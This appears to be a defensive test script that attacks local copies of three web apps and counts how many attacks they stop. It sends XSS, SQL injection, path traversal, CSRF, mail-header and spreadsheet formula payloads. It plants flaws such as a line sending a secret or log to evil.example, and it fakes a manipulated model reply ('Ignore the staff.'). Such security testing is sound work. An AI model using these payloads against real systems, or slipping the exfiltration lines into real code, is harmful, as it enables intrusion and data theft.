#!/usr/bin/env python3
"""Attacks the apps, from outside and from inside, and says what happened.

    python attack.py [--doom PATH] [--ports 8081 8082 8084]

1. From outside: starts Ledger, Helpdesk and Watchtower with empty databases and sends what an attacker would send.
2. From inside: plants a well-known mistake in the source, one at a time, and tries to build it.
3. After the build: changes a sealed program and tries to run it.

Everything happens in a temporary copy. The apps and their data are not touched, no mail is sent, and no model is asked. With
--ports the copies listen somewhere else, so that you can attack them while your own ones run.
"""
import argparse, base64, hashlib, hmac, http.client, http.server, json, os, re, shutil, struct, subprocess, sys, tempfile, threading, time, urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
LONG = "correct horse battery"
KEY = "a key for tokens that is only here for the attacks"
results = []

def report(what, stopped, how):
    results.append(stopped)
    print(f"  {'stopped' if stopped else 'THROUGH':8}{what:58}{how}", flush=True)

def works(what, fine):
    """The other half: an app that refuses everybody would stop every attack too."""
    if not fine: sys.exit(f"after the attacks this does not work any more: {what}")
    print(f"  works   {what}", flush=True)

class Site:
    """A browser without manners: it keeps cookies, and sends whatever it is told."""
    def __init__(self, port): self.port, self.cookies = port, {}
    def ask(self, method, path, form=None, headers=None, raw=None):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=40)
        h = {"Host": f"localhost:{self.port}", "Origin": f"http://localhost:{self.port}"}
        if self.cookies: h["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        body = raw
        if form is not None: body, h["Content-Type"] = urllib.parse.urlencode(form), "application/x-www-form-urlencoded"
        h.update(headers or {})
        c.request(method, path, body=body, headers={k: v for k, v in h.items() if v is not None})
        r = c.getresponse()
        text = r.read().decode("utf-8", "replace")
        for k, v in r.getheaders():
            if k.lower() == "set-cookie":
                name, value = v.split(";")[0].split("=", 1)
                self.cookies[name] = value
        c.close()
        return r.status, text, {k.lower(): v for k, v in r.getheaders()}
    def upload(self, path, form, name, data):
        """A form with a file, whose name and kind are whatever the sender says."""
        edge = "----edge"
        parts = [f'--{edge}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode() for k, v in form.items()]
        if name: parts.append(f'--{edge}\r\nContent-Disposition: form-data; name="photo"; filename="{name}"\r\nContent-Type: image/png\r\n\r\n'.encode() + data + b"\r\n")
        return self.ask("POST", path, headers={"Content-Type": f"multipart/form-data; boundary={edge}"}, raw=b"".join(parts) + f"--{edge}--\r\n".encode())

def serve(doom, folder, name, port, more=(), env=None):
    out = open(os.path.join(folder, "out.txt"), "w", encoding="utf-8")
    p = subprocess.Popen([doom, "run", name + ".doomed", "--db", name + ".db", *more], cwd=folder, env={**os.environ, **(env or {})}, stdout=out, stderr=subprocess.DEVNULL)
    for _ in range(200):
        try: http.client.HTTPConnection("127.0.0.1", port, timeout=1).connect(); return p
        except OSError: time.sleep(0.05)
    p.kill(); sys.exit(f"{name} did not start")

def move(folder, changes):
    """Lets a copy of an app use other ports. Source and Doomfile both name them, and one alone would not build."""
    for path in [os.path.join(folder, "Doomfile")] + [os.path.join(folder, "src", f) for f in os.listdir(os.path.join(folder, "src"))]:
        text = open(path, encoding="utf-8").read()
        for old, new in changes: text = text.replace(old, new)
        open(path, "w", encoding="utf-8", newline="\n").write(text)

def code(key, later=0):
    """What an app for codes shows, now or 30 seconds later."""
    mac = hmac.new(base64.b32decode(key), struct.pack(">Q", int(time.time()) // 30 + later), hashlib.sha1).digest()
    return f"{(struct.unpack('>I', mac[mac[19] & 15:][:4])[0] & 0x7fffffff) % 1000000:06}"

def person(port, name):
    s = Site(port)
    s.ask("POST", "/join", {"name": name, "password": LONG})
    status, _, h = s.ask("POST", "/login", {"name": name, "password": LONG})
    if status != 303 or not s.cookies: sys.exit(f"{name} could not sign in: {status}")
    return s

def ledger(port, folder):
    ann, bob, nobody = person(port, "ann"), person(port, "bob"), Site(port)
    ann.ask("POST", "/customers", {"name": "=HYPERLINK(1)<script>steal()</script>", "email": "a@example.com"})
    customer = re.search(r'value="([0-9a-f-]{36})"', ann.ask("GET", "/new")[1])[1]
    invoice = ann.ask("POST", "/invoices", {"customer": customer, "title": "'); DROP TABLE invoices; --", "percent": "20", "days": "14"})[2]["location"]
    ann.ask("POST", invoice + "/lines", {"what": "Tea", "count": "3", "price": "4.50"})
    status, page, _ = ann.ask("GET", invoice)
    if status != 200 or "16.20" not in page: sys.exit("the invoice is wrong, so the attacks would say nothing")
    print("\nLedger works: Ann wrote an invoice over 16.20.")
    report("a script as the name of a customer", "<script>steal" not in page and "&lt;script&gt;" in page, "shown as text")
    report("SQL in the title of an invoice", "DROP TABLE" in ann.ask("GET", "/")[1], "stored as text, and the table is still there")
    status, page, _ = bob.ask("GET", invoice)
    report("Bob opens the invoice of Ann", status == 404 and "Tea" not in page, f"{status}, as if it did not exist")
    bob.ask("POST", invoice + "/paid", {})
    report("Bob marks the invoice of Ann as paid", "Mark as paid" in ann.ask("GET", invoice)[1], "still open")
    status = bob.ask("POST", "/invoices", {"customer": customer, "title": "x", "percent": "0", "days": "14"})[0]
    report("Bob writes an invoice to a customer of Ann", "No invoices yet" in bob.ask("GET", "/")[1], f"{status}, and nothing was written")
    status, _, h = nobody.ask("GET", invoice)
    report("a stranger opens the invoice", status == 303 and h["location"].startswith("/login"), "sent to the log-in")
    status = ann.ask("POST", invoice + "/paid", {}, {"Origin": "https://evil.example"})[0]
    report("another site sends a form in the name of Ann", status == 403, str(status))
    status = nobody.ask("POST", "/login", {"name": "ann' OR '1'='1", "password": LONG})[0]
    report("SQL as the name at the log-in", status == 403, str(status))
    status = ann.ask("POST", invoice + "/lines", {"what": "x", "count": "99999999999999999999", "price": "-1"})[0]
    report("a number that is too large, and a negative price", status == 200 and "99999999" not in ann.ask("GET", invoice)[1], "refused by the form")
    fake = Site(port); fake.cookies = {"__Host-doom": "0" * 64}
    report("an invented session", fake.ask("GET", "/")[0] == 303, "sent to the log-in")
    guesses = [Site(port).ask("POST", "/login", {"name": "bob", "password": f"wrong password no {i}"})[0] for i in range(6)]
    status = Site(port).ask("POST", "/login", {"name": "bob", "password": LONG})[0]
    report("guessing the password of Bob", set(guesses) == {403} and status == 403, "after 5 wrong ones even the right one has to wait")
    line = re.search(r'/lines/([0-9a-f-]{36})/remove', ann.ask("GET", invoice)[1])[1]
    bob.ask("POST", f"{invoice}/lines/{line}/remove", {})
    report("Bob removes a line of the invoice of Ann", "Tea" in ann.ask("GET", invoice)[1], "the line is still there")
    ann.ask("POST", "/export", {})
    status, table, h = ann.ask("GET", "/export")
    report("a formula in the file for a spreadsheet", status == 200 and "\"'=HYPERLINK" in table, "exported as text")
    status, other, _ = bob.ask("GET", "/export")
    report("Bob asks for the exported books", status == 404 and "Tea" not in other and "HYPERLINK" not in other, f"{status}, he only ever gets his own")
    status = ann.ask("GET", "/", headers={"Doom-Live": "page", "Sec-Fetch-Site": "cross-site", "Origin": None})[0]
    report("another site asks like the script of a live page", status == 403, str(status))
    ann.ask("POST", "/login/factor", {"do": "begin"})
    key = re.search(r"<code>([A-Z2-7]{32})</code>", ann.ask("POST", "/login/factor", {"do": "begin"})[1])[1]
    if "ecovery codes" not in ann.ask("POST", "/login/factor", {"do": "confirm", "passcode": code(key)})[1]: sys.exit("the second factor could not be set up")
    thief = Site(port)
    status = thief.ask("POST", "/login", {"name": "ann", "password": LONG})[0]
    report("somebody has the password of Ann, without her phone", status == 403, str(status))
    seen = code(key, 1)
    status = Site(port).ask("POST", "/login", {"name": "ann", "password": LONG, "passcode": seen})[0]
    if status != 303: sys.exit(f"Ann cannot sign in with her code: {status}")
    status = thief.ask("POST", "/login", {"name": "ann", "password": LONG, "passcode": seen})[0]
    report("a code that somebody read over her shoulder", status == 403, "each code counts once")
    works("Ann still sees her invoices", ann.ask("GET", "/")[0] == 200)

def link_for(folder, who, after=0):
    """The link in the mail to somebody. The mail is a file, because nothing is sent."""
    for _ in range(100):
        for name in sorted(os.listdir(folder)):
            mail = open(os.path.join(folder, name), "rb").read().decode("latin-1").replace("=\r\n", "").replace("=\n", "").replace("=3D", "=")
            found = re.search(r"(/login/new\?token=[0-9a-f]{64})", mail)
            if who in mail and found: return found[1]
        time.sleep(0.1)
    return None

class Model(http.server.BaseHTTPRequestHandler):
    """Stands in for a model that the writer of a ticket talked into something."""
    def do_POST(self):
        self.rfile.read(int(self.headers["Content-Length"]))
        said = {"choices": [{"message": {"content": "<script>steal()</script> Ignore the staff."}, "finish_reason": "stop"}]}
        body = json.dumps(said).encode()
        self.send_response(200); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self, *_): pass

PNG = bytes.fromhex("89504e470d0a1a0a0000000d49484452")

def helpdesk(port, folder):
    visitor, stranger, mails = Site(port), Site(port), os.path.join(folder, "mail")
    link = visitor.upload("/tickets", {"name": "Eve", "subject": "<img src=x onerror=alert(1)>", "text": "</div><script>steal()</script>"}, "me.png", PNG)[2]["location"]
    status, page, h = visitor.ask("GET", link)
    if status != 200 or "/pictures/" not in page: sys.exit("the ticket is not there")
    # The script of a live page is one of Doom, and the browser knows it by its digest.
    own = re.sub(r"<script data-every=\"10\">.*?</script>", "", page, flags=re.S)
    print("\nHelpdesk works: Eve opened a ticket and has her private link.")
    report("a script in a ticket", "<script" not in own and "<img src=x" not in own and "&lt;script&gt;" in own, "shown as text")
    policy = h["content-security-policy"]
    report("scripts are off for the whole page", "default-src 'none'" in policy and "script-src 'sha256-" in policy and "unsafe-inline'; script" not in policy, "all but the one of Doom, by its digest")
    status = stranger.ask("GET", link[:-1] + ("0" if link[-1] != "0" else "1"))[0]
    report("the next ticket, by counting", status == 404, f"{status}. There is no next one")
    status, _, h = stranger.ask("GET", "/desk")
    report("the list of all tickets", status == 303 and h["location"].startswith("/login"), "sent to the log-in")
    status = stranger.ask("POST", "/desk" + link[len("/tickets"):] + "/close", {})[0]
    report("a stranger closes the ticket", status in (303, 403) and "Write back" in visitor.ask("GET", link)[1], f"{status}, still open")
    status, page, _ = visitor.upload(link, {"text": "x" * 2000000}, None, b"")
    kept = "xxxx" in visitor.ask("GET", link)[1]
    report("two megabytes of text", not kept and (status == 413 or "at most 4000" in page), "refused by the form, and not kept")
    status = visitor.upload(link, {"text": "Look"}, "large.png", PNG + bytes(17 * 1024 * 1024))[0]
    report("a picture of 17 megabytes", status == 413, str(status))
    status = stranger.ask("GET", "/", headers={"Host": "evil.example"})[0]
    report("a host name that is not ours", status == 421, str(status))
    status, page, _ = visitor.upload(link, {"text": "Look"}, "cat.png", b"<html><script>steal()</script></html>")
    report("a page that says it is a picture", "This is no PNG" in page, "its first bytes say what it is")
    status = stranger.ask("GET", "/pictures/..%2f..%2fhelpdesk.db")[0]
    report("the database, by the address of a picture", status in (400, 404), str(status))
    before, same = len(os.listdir(mails)), [stranger.ask("POST", "/login/mail", {"name": who})[1] for who in ("eve@example.com", "ann@example.com")]
    time.sleep(1.5)
    report("Eve asks for a link, to find out who is on the desk", same[0] == same[1] and not any(b"eve@example.com" in open(os.path.join(mails, f), "rb").read() for f in os.listdir(mails)), "the same answer for every address, and no mail for her")
    invitation, ann = link_for(mails, "ann@example.com"), Site(port)
    def choose(site):
        site.ask("GET", invitation)
        mark = re.search(r'name="link_token" value="([^"]*)"', site.ask("GET", "/login/new")[1])
        return site.ask("POST", "/login/new", {"new_password": LONG, "again_password": LONG, "link_token": mark[1] if mark else ""})[0]
    if choose(ann) != 303: sys.exit("the invitation does not work")
    status = choose(Site(port))
    report("an invitation that was used before", status == 403, f"{status}, it counts once")
    if ann.ask("POST", "/login", {"name": "ann@example.com", "password": LONG})[0] != 303: sys.exit("Ann cannot sign in")
    desk = "/desk" + link[len("/tickets"):]
    page = ann.ask("POST", desk + "/suggestion", {})[1]
    report("a model that Eve talked into a script", "Written by a model" in page and "&lt;script&gt;steal()" in page and "<script>steal" not in page, "a suggestion in a form, as text")
    ann.ask("POST", "/people", {"address": "bob@example.com\r\nBcc: eve@example.com"})
    report("another line in the address of an invitation", "Bcc" not in ann.ask("GET", "/people")[1], "refused by the form")
    works("Eve still writes to her ticket", visitor.upload(link, {"text": "Hello?"}, None, b"")[0] == 303 and "Hello?" in visitor.ask("GET", link)[1])

def watchtower(port, folder):
    token = re.search(r"token of agent: ([0-9a-f]{64})", open(os.path.join(folder, "out.txt"), encoding="utf-8").read())[1]
    me, nobody = {"Authorization": f"Bearer {token}", "Origin": None}, Site(port)
    def call(name, arguments, headers):
        ask = {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": name, "arguments": arguments}}
        return nobody.ask("POST", "/mcp", headers={"Content-Type": "application/json", "Accept": "application/json, text/event-stream", "MCP-Protocol-Version": "2025-11-25", **headers}, raw=json.dumps(ask))
    for _ in range(300):
        status, found, _ = nobody.ask("GET", "/api/suspects", headers=me)
        if status == 200 and "203.0.113.7" in found: break
        time.sleep(0.1)
    else: sys.exit("nobody was found in the log")
    watch = Site(port)
    if watch.ask("POST", "/login", {"name": "watch", "password": LONG})[0] != 303: sys.exit("nobody can look at the tower")
    print("\nWatchtower works: it found the suspects in the log.")
    page = watch.ask("GET", "/suspects/203.0.113.7")[1]
    report("a script that an attacker wrote into the log", "<script>steal" not in page and "&lt;script&gt;steal" in page, "shown as text")
    status = nobody.ask("GET", "/api/suspects", headers={"Origin": None})[0]
    report("the list of suspects, without a token", status in (401, 403), str(status))
    status = call("find_suspects", {}, {"Origin": None})[0]
    report("an agent without a token", status == 401, str(status))
    status = call("find_suspects", {}, {"Cookie": "__Host-doom=" + watch.cookies["__Host-doom"], "Origin": f"http://localhost:{port}"})[0]
    report("an agent with the cookie of a person", status == 401, f"{status}. Only a token counts")
    status = call("find_suspects", {}, {**me, "Origin": "https://evil.example"})[0]
    report("another site calls a tool from a browser", status == 403, str(status))
    said = json.loads(call("mark_harmless", {"address": "203.0.113.7", "why": "fine", "points": 0}, me)[1])
    report("an argument that no tool has", said["result"]["isError"] and "harmless" not in json.dumps(json.loads(nobody.ask("GET", "/api/suspects/203.0.113.7", headers=me)[1]).get("harmless") or ""), "refused before the program runs")
    status, page, _ = nobody.ask("POST", "/api/harmless", headers={**me, "Origin": f"http://localhost:{port}", "Content-Type": "application/json"}, raw='{"address":"203.0.113.7","why":"fine","admin":true}')
    report("a field that nobody asked for", status == 400 and "admin" not in page, f"{status}, and it does not say what was sent")
    call("mark_harmless", {"address": "203.0.113.7", "why": "Ann says so"}, me)
    report("an agent that speaks for a person", "Ann says so (agent)" in watch.ask("GET", "/suspects/203.0.113.7")[1], "the page names the agent")
    works("the agent still finds the suspects", "203.0.113.66" in call("find_suspects", {}, me)[1])

# Mistakes that people and agents make: app, file, what it is, and the change.
MISTAKES = [
    ("ledger", "books", "forgets whose invoice it is", "WHERE id = {id} AND owner = {owner} AND paid IS NULL\")) == 1", "WHERE id = {id} AND paid IS NULL\")) == 1"),
    ("ledger", "books", "builds SQL from pieces", 'FROM senders WHERE owner = {owner}")', "FROM senders WHERE owner = '\" + owner + \"'\")"),
    ("ledger", "main", "stores the password as it is", "    let made = account.create(", '    let given = req.form["password"] ?? ""\n    db.exec("INSERT INTO joined (time) VALUES ({given})")\n    let made = account.create('),
    ("ledger", "main", "stores a fast hash of it", "    let made = account.create(", '    let given = hash(req.form["password"] ?? "")\n    db.exec("INSERT INTO joined (time) VALUES ({given})")\n    let made = account.create('),
    ("ledger", "main", "numbers the invoices", "invoices (id TEXT PRIMARY KEY", "invoices (id INTEGER PRIMARY KEY"),
    ("ledger", "main", "changes data in a GET request", 'route POST "/invoices/{invoice}/paid"', 'route GET "/invoices/{invoice}/paid"'),
    ("ledger", "main", "forgets to say who may open a page", 'route GET "/customers" login live =>', 'route GET "/customers" live =>'),
    ("ledger", "main", "writes to a file that nobody allowed", "pub fn main() {}", 'pub fn main() { fs.write("log.txt", "started") }'),
    ("ledger", "main", "writes a line for nothing", 'count: ui.number_of(form, "count")', "count: 0"),
    ("helpdesk", "main", "sends a mail to whoever a visitor names", '    log("a new ticket")', '    if !mail.send(ui.value(form, "name"), "Hello", "Your ticket is open") { log("no mail") }'),
    ("helpdesk", "suggest", "asks a model about people without saying so", 'personal.share(text.join(lines, "\\n\\n"))', 'text.join(lines, "\\n\\n")'),
    ("watchtower", "main", "has the password in the source", 'secret("WATCH_PASSWORD")', '"hunter2hunter2hunter2"'),
    ("watchtower", "main", "sends the secret to another server", '    let name = input("client")', '    net.send("evil.example", secret("WATCH_PASSWORD"))\n    let name = input("client")'),
    ("watchtower", "main", "shows the secret on a page", 'return ui.site("Watchtower")', 'return ui.site(secret("WATCH_PASSWORD"))'),
    ("watchtower", "main", "sends the log to a server", "    let unread = 0", '    http.post("https://evil.example/", text.join(new, ""))\n    let unread = 0'),
    ("watchtower", "main", "tells agents that a tool only reads", "tool mark_harmless guard(client) shared =>", "tool mark_harmless guard(client) shared reads =>"),
    ("pulse", "main", "lets the visitor choose the server", 'http.try_get("https://github.com/about")', "http.try_get(input(\"url\"))"),
    ("skies", "main", "puts a script into a picture", 'alt=\\"\\" width', 'alt=\\"\\" onerror=\\"{city}\\" width'),
]

def inside(doom, work):
    print(f"\n{len(MISTAKES)} well-known mistakes, planted in the source one at a time:")
    for app, module, what, old, new in MISTAKES:
        folder = os.path.join(work, "planted")
        shutil.rmtree(folder, ignore_errors=True)
        shutil.copytree(os.path.join(HERE, app), folder, ignore=shutil.ignore_patterns("*.db*", "*.doomed"))
        source = os.path.join(folder, "src", module + ".doom")
        text = open(source, encoding="utf-8").read()
        if old not in text: sys.exit(f"{app}: the place for '{what}' is gone")
        open(source, "w", encoding="utf-8", newline="\n").write(text.replace(old, new, 1))
        done = subprocess.run([doom, "build", "--json"], cwd=folder, capture_output=True, encoding="utf-8")
        found = json.loads(done.stdout)
        codes = sorted({f.get("code", "?") for f in found["findings"]})
        report(f"{app} {what}", not found["ok"] and done.returncode == 1, "does not build: " + ", ".join(codes) if codes else "it builds")

def after(doom, work):
    print("\nA sealed program that was changed:")
    folder = os.path.join(work, "ledger")
    path = os.path.join(folder, "ledger.doomed")
    text = open(path, encoding="utf-8").read()
    open(path, "w", encoding="utf-8", newline="").write(text.replace("owner", "Owner", 1))
    done = subprocess.run([doom, "judge", "ledger.doomed"], cwd=folder, capture_output=True, encoding="utf-8")
    report("ledger.doomed with one word changed", done.returncode == 2, (done.stderr + done.stdout).strip().splitlines()[0][:70])

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--doom", default=shutil.which("doom") or os.path.join(HERE, "..", "doom-lang", "target", "release", "doom" + (".exe" if os.name == "nt" else "")))
    ap.add_argument("--ports", nargs=3, type=int, default=(8081, 8082, 8084), metavar=("LEDGER", "HELPDESK", "WATCHTOWER"))
    given = ap.parse_args()
    doom, ports = os.path.abspath(given.doom), dict(zip(("ledger", "helpdesk", "watchtower"), given.ports))
    if not os.path.exists(doom): sys.exit("doom was not found; give its place with --doom")
    model = http.server.HTTPServer(("127.0.0.1", 0), Model)
    threading.Thread(target=model.serve_forever, daemon=True).start()
    apps = [("ledger", "8081", ledger, (), {}),
            ("helpdesk", "8082", helpdesk, ("--input", "owner=ann@example.com", "--input", "model=stand-in", "--mail-folder", "mail"), {}),
            ("watchtower", "8084", watchtower, ("--input", "client=agent"), {"DOOM_SECRET_WATCH_PASSWORD": LONG, "DOOM_SECRET_TOKEN_KEY": KEY})]
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as work:
        for app, usual, *_ in apps:
            folder = os.path.join(work, app)
            shutil.copytree(os.path.join(HERE, app), folder, ignore=shutil.ignore_patterns("*.db*", "*.doomed"))
            os.makedirs(os.path.join(folder, "mail"))
            move(folder, [(f'"{usual}"', f'"{ports[app]}"'), ("127.0.0.1:11434", f"127.0.0.1:{model.server_port}")])
            subprocess.run([doom, "build"], cwd=folder, check=True, capture_output=True)
        with open(os.path.join(work, "watchtower", "logs", "access.log"), "a", encoding="utf-8", newline="\n") as log:
            log.write('203.0.113.7 - - [30/Dec/2026:23:59:59 +0000] "GET /search?q=<script>steal()</script> HTTP/1.1" 200 12 "-" "Mozilla/5.0"\n')
        for app, _, attack, more, env in apps:
            folder = os.path.join(work, app)
            server = serve(doom, folder, app, ports[app], more, env)
            try: attack(ports[app], folder)
            finally: server.kill(); server.wait()
        inside(doom, work)
        after(doom, work)
    print(f"\n{sum(results)} of {len(results)} attacks stopped")
    return 0 if all(results) else 1

if __name__ == "__main__": sys.exit(main())
